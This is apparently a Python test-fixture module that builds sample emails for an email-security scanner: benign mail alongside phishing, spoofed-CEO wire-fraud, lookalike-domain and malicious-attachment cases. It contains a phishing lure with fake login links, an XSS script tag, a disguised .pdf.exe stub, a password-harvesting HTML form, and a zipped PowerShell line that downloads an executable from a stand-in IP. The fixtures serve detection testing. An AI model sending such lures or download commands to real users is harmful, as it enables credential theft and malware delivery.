import io
import zipfile
from email.message import EmailMessage


def build_benign_email() -> bytes:
    msg = EmailMessage()
    msg["From"] = "Alice Johnson <alice@trustedcorp.com>"
    msg["To"] = "bob@trustedcorp.com"
    msg["Subject"] = "Quarterly Architecture Sync Notes"
    msg["Date"] = "Mon, 24 Nov 2026 10:15:00 +0000"
    msg["Message-ID"] = "<sync-20261124@trustedcorp.com>"
    msg["Authentication-Results"] = "mx.trustedcorp.com; spf=pass smtp.mailfrom=trustedcorp.com; dkim=pass header.d=trustedcorp.com; dmarc=pass header.from=trustedcorp.com"
    msg["Received"] = "from mail.trustedcorp.com (198.51.100.10) by mx.trustedcorp.com with ESMTPS; Mon, 24 Nov 2026 10:15:02 +0000"
    msg.set_content("Hi Bob,\n\nAttached are the meeting notes from today. See https://trustedcorp.com/docs/q4.\n\nBest,\nAlice")
    return msg.as_bytes()


def build_phishing_email() -> bytes:
    msg = EmailMessage()
    msg["From"] = "PayPal Security <support@paypa1-verify.tk>"
    msg["Reply-To"] = "collector@evil-drop.xyz"
    msg["Return-Path"] = "<bounce@evil-drop.xyz>"
    msg["To"] = "victim@company.com"
    msg["Subject"] = "URGENT: Your account will be locked - Immediate action required"
    msg["Date"] = "Tue, 25 Nov 2026 08:00:00 +0000"
    msg["Message-ID"] = "<phish-991@evil-drop.xyz>"
    msg["Authentication-Results"] = "mx.company.com; spf=fail smtp.mailfrom=evil-drop.xyz; dkim=fail header.d=paypa1-verify.tk; dmarc=fail header.from=paypa1-verify.tk"
    msg["Received"] = "from relay.evil-drop.xyz (203.0.113.55) by mx.company.com with ESMTP; Tue, 25 Nov 2026 08:00:05 +0000"
    msg["Received"] = "from internal-host (10.0.0.12) by relay.evil-drop.xyz with SMTP; Tue, 25 Nov 2026 09:30:00 +0000"

    plain = (
        "Urgent: Unauthorized login detected. Your account will be locked.\n"
        "Verify your account immediately at https://paypa1-login.tk/signin?redirect=https://evil.xyz&token=123\n"
        "Or visit http://198.51.100.99/login"
    )
    html = """<html><body><script>alert('xss')</script>
    <p>Urgent! <a href="https://paypa1-login.tk/signin?redirect=https://evil.xyz">Verify your account</a></p>
    </body></html>"""
    msg.set_content(plain)
    msg.add_alternative(html, subtype="html")
    return msg.as_bytes()


def build_suspicious_email() -> bytes:
    msg = EmailMessage()
    msg["From"] = "Billing Alerts <alerts@gmail.com>"
    msg["Reply-To"] = "finance-desk@other-domain.org"
    msg["To"] = "ap@company.com"
    msg["Subject"] = "Overdue invoice notification"
    msg["Message-ID"] = "<inv-442@gmail.com>"
    msg["Authentication-Results"] = "mx.company.com; spf=softfail; dkim=neutral; dmarc=none"
    msg["Received"] = "from mail.gmail.com (198.51.100.22) by mx.company.com with ESMTPS; Tue, 25 Nov 2026 09:00:00 +0000"
    msg.set_content("Please review the overdue invoice via https://bit.ly/3xFakeLink and confirm your identity.")
    return msg.as_bytes()


def build_spoofed_sender_email() -> bytes:
    msg = EmailMessage()
    msg["From"] = '"CEO (ceo@trustedcorp.com)" <attacker@mail-spoof.icu>'
    msg["To"] = "payroll@trustedcorp.com"
    msg["Subject"] = "Urgent wire transfer needed"
    msg["Message-ID"] = "<spoof-1@mail-spoof.icu>"
    msg["Received"] = "from mail-spoof.icu (203.0.113.77) by mx.trustedcorp.com with ESMTP; Tue, 25 Nov 2026 07:00:00 +0000"
    msg.set_content("Please process an urgent wire transfer immediately.")
    return msg.as_bytes()


def build_missing_auth_email() -> bytes:
    msg = EmailMessage()
    msg["From"] = "newsletter@example.org"
    msg["To"] = "reader@company.com"
    msg["Subject"] = "Weekly Community Digest"
    msg["Date"] = "Tue, 25 Nov 2026 06:00:00 +0000"
    msg["Message-ID"] = "<digest-1@example.org>"
    msg["Received"] = "from smtp.example.org (198.51.100.44) by mx.company.com with ESMTP; Tue, 25 Nov 2026 06:00:01 +0000"
    msg.set_content("Hello! Here are this week's community updates without tracking links.")
    return msg.as_bytes()


def build_multi_url_email() -> bytes:
    msg = EmailMessage()
    msg["From"] = "admin@portal.example.com"
    msg["To"] = "user@company.com"
    msg["Subject"] = "Portal Links"
    msg["Message-ID"] = "<multi-url@portal.example.com>"
    msg["Received"] = "from portal.example.com (198.51.100.60) by mx.company.com with ESMTP; Tue, 25 Nov 2026 11:00:00 +0000"
    msg.set_content(
        "Links:\n"
        "1. https://xn--pypal-4ve.com/login\n"
        "2. https://bit.ly/testshort\n"
        "3. http://203.0.113.10/password/reset?next=http://evil.tk\n"
        "4. https://micr0soft.com/oauth\n"
    )
    return msg.as_bytes()


def build_email_with_attachments() -> bytes:
    msg = EmailMessage()
    msg["From"] = "scanner@vendor-notify.xyz"
    msg["To"] = "user@company.com"
    msg["Subject"] = "Scanned Document Attached"
    msg["Message-ID"] = "<att-01@vendor-notify.xyz>"
    msg["Received"] = "from vendor-notify.xyz (203.0.113.88) by mx.company.com with ESMTP; Tue, 25 Nov 2026 12:00:00 +0000"
    msg.set_content("Please open the attached invoice and credential form.")

    # Attachment 1: Disguised PE executable with double extension .pdf.exe
    pe_payload = b"MZ" + b"\x90" * 40 + b"This program cannot be run in DOS mode" + b"\x00" * 20
    msg.add_attachment(pe_payload, maintype="application", subtype="octet-stream", filename="invoice.pdf.exe")

    # Attachment 2: HTML credential harvester matching YARA rule
    html_att = b'<html><body><form action="/post"><input type="password" name="pw"><p>Verify your account and sign in</p></form></body></html>'
    msg.add_attachment(html_att, maintype="text", subtype="html", filename="login_form.html")

    # Attachment 3: ZIP archive containing a script
    zbuf = io.BytesIO()
    with zipfile.ZipFile(zbuf, "w") as zf:
        zf.writestr("run_me.ps1", "Invoke-WebRequest -Uri http://203.0.113.5/p.exe")
    msg.add_attachment(zbuf.getvalue(), maintype="application", subtype="zip", filename="docs.zip")

    return msg.as_bytes()


def build_malformed_email() -> bytes:
    return b"Subject: Broken\r\n\x00BinaryNullByteWithoutFromHeader\r\nCorrupted body"


def build_multipart_utf8_email() -> bytes:
    msg = EmailMessage()
    msg["From"] = "Support <support@acme.org>"
    msg["To"] = "user@acme.org"
    msg["Subject"] = "Multi-part Encoding Check"
    msg["Message-ID"] = "<mp-utf8@acme.org>"
    msg["Received"] = "from mail.acme.org (198.51.100.12) by mx.acme.org with ESMTPS; Tue, 25 Nov 2026 12:30:00 +0000"
    msg.set_content("Café update — plain text part with SHA256: " + ("a" * 64), charset="utf-8")
    msg.add_alternative("<p>Café update — <strong>HTML part</strong></p>", subtype="html", charset="utf-8")
    return msg.as_bytes()
